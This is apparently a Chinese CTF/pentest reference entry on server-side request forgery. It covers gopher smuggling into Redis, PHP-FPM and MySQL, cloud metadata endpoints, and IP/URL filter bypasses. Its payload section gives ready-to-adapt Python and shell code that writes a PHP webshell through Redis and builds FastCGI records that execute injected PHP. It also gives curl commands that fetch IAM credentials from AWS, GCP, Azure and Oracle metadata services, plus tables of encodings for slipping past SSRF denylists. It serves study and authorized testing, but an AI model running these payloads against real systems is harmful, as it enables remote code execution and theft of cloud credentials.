---
id: ssrf-protocol-smuggling-and-cloud-imds
title: "SSRF 协议偷渡与云元数据：Gopher、Redis、FastCGI、MySQL、IMDS"
category: 01-Web
subcategory: ssrf
granularity: payload
summary: "SSRF 下 Gopher 打 Redis/FastCGI/MySQL、IP 编码绕过与云元数据端点"
prerequisites:
  - "可控 URL/协议/请求头，sink 真正实现 gopher 或可跟随重定向、请求内部地址"
  - "目标内网服务可达且认证状态已知；FastCGI 需已知有效 PHP 路径，Redis/MySQL 需无认证或凭据已知"
  - "云元数据攻击要求实例身份/元数据服务已启用、实例可访问 169.254.169.254 等链路本地地址，且 Sink 能带所需 Header 或可构造原始请求"
reliability: medium
tags: [ssrf, gopher, redis, fastcgi, php-fpm, mysql, cloud-metadata, imds, 169.254.169.254, ip-bypass, dns-rebinding, egress, oast]
sources:
  - "D:/MyMarkdown/CTF-Resources/PayloadsAllTheThings/Server Side Request Forgery/README.md"
  - "D:/MyMarkdown/CTF-Resources/PayloadsAllTheThings/Server Side Request Forgery/SSRF-Advanced-Exploitation.md"
  - "D:/MyMarkdown/CTF-Resources/PayloadsAllTheThings/Server Side Request Forgery/SSRF-Cloud-Instances.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/pentesting-web/ssrf-server-side-request-forgery/cloud-ssrf.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/network-services-pentesting/9000-pentesting-fastcgi.md"
  - "D:/Workspace/ctf/ctf-skills/ctf-web/server-side-advanced-4.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

`gopher://HOST:PORT/_<raw-urlencoded-bytes>` 的关键是 `_` 之后的百分号编码会还原为原始 TCP 字节；它没有 HTTP 方法、Header 或 TLS，因此既能打文本协议，也能发 FastCGI 记录。`gopher:///127.0.0.1:PORT/_...`（无 host 的写法）可测试只对带 host URL 做 scheme 校验的解析差异。

| 目标服务 | 默认端口 | 协议要点 | 成功前提 | 典型结果 |
|---|---|---|---|---|
| Redis | 6379 | 文本 inline 命令或 RESP；命令以 `\r\n` 结尾 | 无密码/可发送 AUTH；`protected-mode` 未拦截；`CONFIG SET dir/dbfilename` 与 `SAVE` 可用；目录可写且 Web 可执行 PHP | 写 `.php` 文件、改 SSH key、cron 等 |
| PHP-FPM/FastCGI | 9000（约定，不固定） | 二进制 `FCGI_BEGIN_REQUEST`/`PARAMS`/`STDIN` 记录，必须有结束记录 | 已知存在的 `SCRIPT_FILENAME`；`PHP_VALUE`/`PHP_ADMIN_VALUE` 能设置 `auto_prepend_file`；FPM 监听可达 | `php://input` 中的代码被执行 |
| MySQL | 3306 | 握手后发送认证响应与 `COM_QUERY`；查询包序列号从 0 开始 | 最好是无密码账户；否则需按服务器 salt/认证插件构造响应；不要套用固定静态认证包 | 读/延时外带；能否堆叠取决于协议与客户端 |

| 云/平台 | 元数据端点（可改 API 版本） | Header/认证 | 约束 |
|---|---|---|---|
| AWS EC2 IMDSv1 | `http://169.254.169.254/latest/meta-data/` | 无 | 直接 GET；慢速回显需看 Sink |
| AWS EC2 IMDSv2 | `http://169.254.169.254/latest/api/token` + 元数据路径 | `PUT` + `X-aws-ec2-metadata-token-ttl-seconds`；读取带 `X-aws-ec2-metadata-token` | 简单 URL 抓取器通常无法完成；`X-Forwarded-For` 取 token 会被拒；容器受 hop limit 限制 |
| AWS IPv6 IMDS | `http://[fd00:ec2::254]/latest/meta-data/` | 同 IMDS 版本规则 | 仅 Nitro 且显式启用 IPv6 元数据；只封 IPv4 的 denylist 会漏 |
| AWS ECS | `http://169.254.170.2/v2/credentials/<RELATIVE_URI>` | 无固定额外头；路径来自 `AWS_CONTAINER_CREDENTIALS_RELATIVE_URI` | 需先通过 SSRF/LFI 读到环境变量中的 URI |
| AWS EKS Pod Identity | `http://169.254.170.23/v1/credentials` | `Authorization` 取环境变量/令牌文件 | 需 `AWS_CONTAINER_CREDENTIALS_FULL_URI` 与 `AWS_CONTAINER_AUTHORIZATION_TOKEN_FILE`；IPv6 还有 `[fd00:ec2::23]` |
| GCP | `http://169.254.169.254/computeMetadata/v1/` 或 `http://metadata.google.internal/computeMetadata/v1/` | `Metadata-Flavor: Google` | 多数路径需 Header；旧 `v1beta1` 曾可免 Header，按当前环境测试 |
| Azure VM | `http://169.254.169.254/metadata/instance?api-version=2021-12-13` | `Metadata: true`；不得带 `X-Forwarded-For` | 无法加 Header 时先看 `http://169.254.169.254/metadata/v1/instanceinfo`（不要求该 Header） |
| Alibaba Cloud | `http://100.100.100.200/latest/meta-data/` | 基础元数据路径；加固实例可能另行要求 token | 先探测路径和实例配置，不要假定始终无认证 |
| Oracle Cloud | `http://169.254.169.254/opc/v2/instance/` | `Authorization: Bearer Oracle`；拒绝 `Forwarded`/`X-Forwarded-*` | 旧 `/opc/v1`、`/openstack` 或 `192.0.0.192/latest/` 在 IMDSv2-only 实例上可能 404 |
| DigitalOcean | `http://169.254.169.254/metadata/v1.json` | 无 | 单请求可拿整套元数据 |
| Hetzner Cloud | `http://169.254.169.254/hetzner/v1/metadata` | 无 | 实例/region 等字段 |
| Kubernetes etcd（v2 API） | `http://127.0.0.1:2379/v2/keys/?recursive=true` | 取决于 etcd 认证 | 仅 etcd v2 API 开启时可用；有 `version` 端点可用于确认 |
| Docker Engine API | `http://127.0.0.1:2375/v1.24/containers/json` | 未启用 TLS 且暴露 TCP 时 | 默认 Unix socket 不通过 HTTP URL 访问，需 Sink 支持 unix socket |

IP/URL 解析绕过候选（每个 Sink 的解析器不同，必须实测）：

| 形式 | 示例 | 备注 |
|---|---|---|
| 十进制整数 | `http://2852039166/` | 等于 `169.254.169.254`；`2130706433` 等于 `127.0.0.1` |
| 十六进制 / 八进制 | `http://0xA9FEA9FE/`、`http://0251.0376.0251.0376/` | 部分解析器接受；也可能被规范化 |
| IPv6 映射 | `http://[::ffff:a9fe:a9fe]/`、`http://[::1]/` | 需 Sink 支持方括号 IPv6；`[fd00:ec2::254]` 是 AWS 专用 IPv6 端点 |
| 省略/IPv4 简写 | `http://127.1/`、`http://0/`、`http://127.127.127.127/` | `127/8` 在 Linux 通常环回；注意代理/容器网络 |
| 解析差异 | `http://127.1.1.1:80\@127.2.2.2:80/`、`http://1.1.1.1 &@2.2.2.2# @3.3.3.3/` | 不同库可能取不同 host；用同一后端实际行为验证 |
| 重定向 | `https://.../redirect?to=http://169.254.169.254/` | 用 307/308 保留方法/请求体；允许任意重定向才有用 |
| DNS 技巧 | `127.0.0.1.nip.io`、`*.localhost`、DNS rebinding 域名 | 受解析器首次解析/二次解析与 DNS 缓存影响；需要可控权威 DNS 时更可靠 |
| 畸形 scheme / host | `gopher:///127.0.0.1:6379/_...`、`http:127.0.0.1/` | 针对“只检查带 host 的 URL”或将 scheme 字符串当 URL 的应用 |

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

- 协议支持是 SSRF 的第一道门槛：`requests`/`urllib` 往往不直接支持 `gopher`；curl、PHP 封装、Java URL/HTTP 客户端及自定义抓取器支持情况各异。先用回连验证“请求确实发出”和“能否带自定义 scheme/Header”，再谈打内网服务。
- Gopher URL 的百分号编码必须只做一次或按 Sink 的解码层数精确编码；常见做法是 `quote(raw, safe="")`，若应用会先 `urldecode` 再交给客户端则做二次编码。URL 长度、响应超时和自动关闭连接会决定 Redis `SAVE`/FastCGI 多记录是否完整送达。
- Redis：优先 inline 命令（每条以 `\r\n` 结束），`CONFIG SET dir` 指向 Web 可写目录、`dbfilename` 指向可访问的 `.php`、`SET` 写入带 `<?php` 的 value、`SAVE` 落盘。需验证 Redis 未启用认证/ACL、`CONFIG` 文件未被 rename 或禁用，且后端 PHP 会解析该文件；RDB 二进制头不会阻止 PHP 找到 `<?php` 标签。
- FastCGI：必须构造原始记录流，包括 `FCGI_BEGIN_REQUEST`、`FCGI_PARAMS`、空 `PARAMS`、`FCGI_STDIN`、空 `STDIN`；只发 PARAMS 或只发 HTTP 文本都会被静默丢弃。`SCRIPT_FILENAME` 必须是已存在的文件，`auto_prepend_file=php://input` 依赖目标 SAPI 接受 `PHP_VALUE`（有的环境需 `PHP_ADMIN_VALUE`）且`allow_url_include` 可开。
- MySQL：Gopher 请求必须包含客户端认证响应，而它取决于服务器握手包里的 salt 与 `mysql_native_password`/`caching_sha2_password` 等插件。无密码账户可用 Gopherus 之类的工具生成；有密码时先抓一次真实会话，抽出发往服务器的认证响应，再拼 `COM_QUERY`。固定静态 payload 不能跨实例复用。
- 云元数据：IMDSv2 需要先用 `PUT` 获取 token 再带 Header 请求；Azure/GCP/Oracle 也要求自定义 Header。普通“只抓 URL、不能加 Header”的 SSRF 只能利用不需要 Header 的旧路径或辅助端点（如 Azure `instanceinfo`），不要直接宣称能读 IAM 凭据。
- Oracle/Azure 会拒绝转发头，部分服务拒绝 `X-Forwarded-For`；若 Sink 自动加这些 Header，可能被元数据服务直接拒绝。AWS IMDSv2 token 的 hop limit=1 会让容器内请求拿不到 token，但元数据本身的 IPv6/ECS/EKS 端点可能仍可达。
- 云身份端点不只是“169.254.169.254”：ECS 需要容器凭据相对 URI，EKS Pod Identity 需要 token 文件/环境变量，否则即使 SSRF 命中端点也只会拿不到凭据。
- 出网与回调：盲 SSRF 通过 HTTP(S)/DNS 回连验证；Gopher 打内部 Redis/FastCGI 通常看不到响应，使用允许的 OOB 管道（写入 Web 文件后访问、SSRF 读回、DNS 外带）验证。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

```python
# 生成 gopher URL：Redis 6379，raw = 多条以 CRLF 结尾的命令；_ 后为原始 TCP 字节
from urllib.parse import quote
def gopher_url(host, port, raw, double_encode=False):
    enc = quote(raw, safe="")
    if double_encode:          # Sink 会先 urldecode 一次时使用
        enc = quote(enc, safe="")
    return f"gopher://{host}:{port}/_{enc}"

cmds = [
    b"CONFIG SET dir /var/www/html",
    b"CONFIG SET dbfilename x7f3a.php",
    b'SET x "<?php system($_GET[0]);?>"'.encode(),
    b"SAVE",
]
raw = b"\r\n".join(cmds) + b"\r\n"
print(gopher_url("127.0.0.1", 6379, raw))
```

```python
# FastCGI：发完整记录到 9000；脚本路径必须是目标上真实存在的 PHP 文件
import struct
from urllib.parse import quote
def rec(typ, data, rid=1):
    return struct.pack("!BBHHBB", 1, typ, rid, len(data), 0, 0) + data
def pair(k, v):
    kb, vb = k.encode(), v.encode()
    def n(x): return bytes([x]) if x < 128 else struct.pack("!I", x | 0x80000000)
    return n(len(kb)) + n(len(vb)) + kb + vb

body = b'<?php system($_GET[0]);?>'
params = b"".join([
    pair("SCRIPT_FILENAME", "/var/www/html/index.php"),
    pair("SCRIPT_NAME", "/index.php"),
    pair("REQUEST_METHOD", "POST"),
    pair("CONTENT_LENGTH", str(len(body))),
    pair("PHP_VALUE", "allow_url_include=1\nauto_prepend_file=php://input"),
])
raw = (rec(1, struct.pack("!HB5x", 1, 0))       # BEGIN_REQUEST
       + rec(4, params) + rec(4, b"")           # PARAMS + 结束
       + rec(5, body) + rec(5, b""))             # STDIN + 结束
print("gopher://127.0.0.1:9000/_" + quote(raw, safe=""))
```

```bash
# Redis 也可手工验证；若 Redis 需要 AUTH，在命令前插入 AUTH <password>
# gopher://127.0.0.1:6379/_CONFIG%20SET%20dir%20/var/www/html%0D%0ACONFIG%20SET%20dbfilename%20x.php%0D%0ASET%20x%20%22%3C%3Fphp%20system($_GET[0]);%3F%3E%22%0D%0ASAVE%0D%0A

# MySQL：需要与目标握手匹配的认证包；无密码账户可先用 Gopherus 生成，再替换其中 SQL
python2 gopherus.py --exploit mysql
# 或先抓一次真实会话，提取发往 3306 的握手响应字节，再追加 COM_QUERY 包
tcpdump -i lo -s0 -w mysql.pcap port 3306
# 查询包格式（认证响应之后单独发）：3 字节小端长度 + 序列号 0 + 0x03 + SQL
```

```bash
# AWS IMDSv2：先把 token 取到，再带 Header 请求；不要只测 /latest/meta-data/
TOKEN=$(curl -sX PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600' \
  http://169.254.169.254/latest/api/token)
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/
# GCP / Azure / Oracle
curl -s -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/
curl -s -H 'Metadata: true' 'http://169.254.169.254/metadata/instance?api-version=2021-12-13'
curl -s -H 'Authorization: Bearer Oracle' http://169.254.169.254/opc/v2/instance/
# ECS 相对 URI 来自环境变量；EKS Pod Identity 还要带 Authorization token
curl -s "http://169.254.170.2${AWS_CONTAINER_CREDENTIALS_RELATIVE_URI}"
```

```python
# 仅做回连/响应差异的分阶段探测：先确认 Sink 支持 gopher，再打内网
import requests
TARGET = "http://TARGET/fetch"
probes = [
    "http://OAST_DOMAIN/ssrf-baseline",
    "http://127.0.0.1:6379/",
    "gopher://127.0.0.1:6379/_PING%0D%0A",
]
for url in probes:
    try:
        r = requests.get(TARGET, params={"url": url}, timeout=10)
        print(url, r.status_code, r.text[:120])
    except requests.RequestException as e:
        print(url, type(e).__name__, e)
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 翻车现象 | 根因 | 直接修法 |
|---|---|---|
| `gopher://` 报 unsupported scheme、被重写成 `http`，或 IP 编码绕过无效 | Sink 的 HTTP 客户端未实现 gopher、协议白名单只映射 http/https，或库会先把 IP 规范化 | 先测回连和 scheme 报错；尝试 `dict://`、重定向、IP 编码或 `gopher:///` 解析差异；以实际解析行为为准，无支持时转向 HTTP 元数据路径 |
| Redis 连接成功但 Web Shell 没生成 | Redis 有认证、`protected-mode`、`CONFIG` 被禁用/改名，或目标目录不可写、PHP 不解析 | 用 `PING`/`INFO` 确认服务；检查 ACL/认证、`CONFIG GET dir`、写权限和 Web 路径访问 |
| FastCGI 无响应或 502/空响应 | 发了 HTTP 文本/缺 `BEGIN_REQUEST` 或结束记录、脚本路径不存在、`PHP_VALUE` 不生效 | 换用真实脚本路径；核对 FastCGI 记录类型与结束记录；试 `PHP_ADMIN_VALUE`；用本地 `cgi-fcgi` 先验证 |
| MySQL 始终认证失败 | 使用了与目标握手不匹配的静态认证包，或账户有密码/插件不同 | 用无密码账户或从 pcap 提取客户端握手响应；确认 `mysql_native_password`/`caching_sha2_password` 与 salt；不要把固定 payload 当通用 |
| 云元数据读到 404/401/无凭据 | IMDSv2 Header 未发送、API 版本不匹配、Header 被代理增加/剥离、无实例角色 | 逐项验证 token、API 版本、Header 与转发头；查 ECS/EKS 环境变量；Oracle 试 `/opc/v2/`，Azure 试 `instanceinfo` 判断无 Header 可达性 |
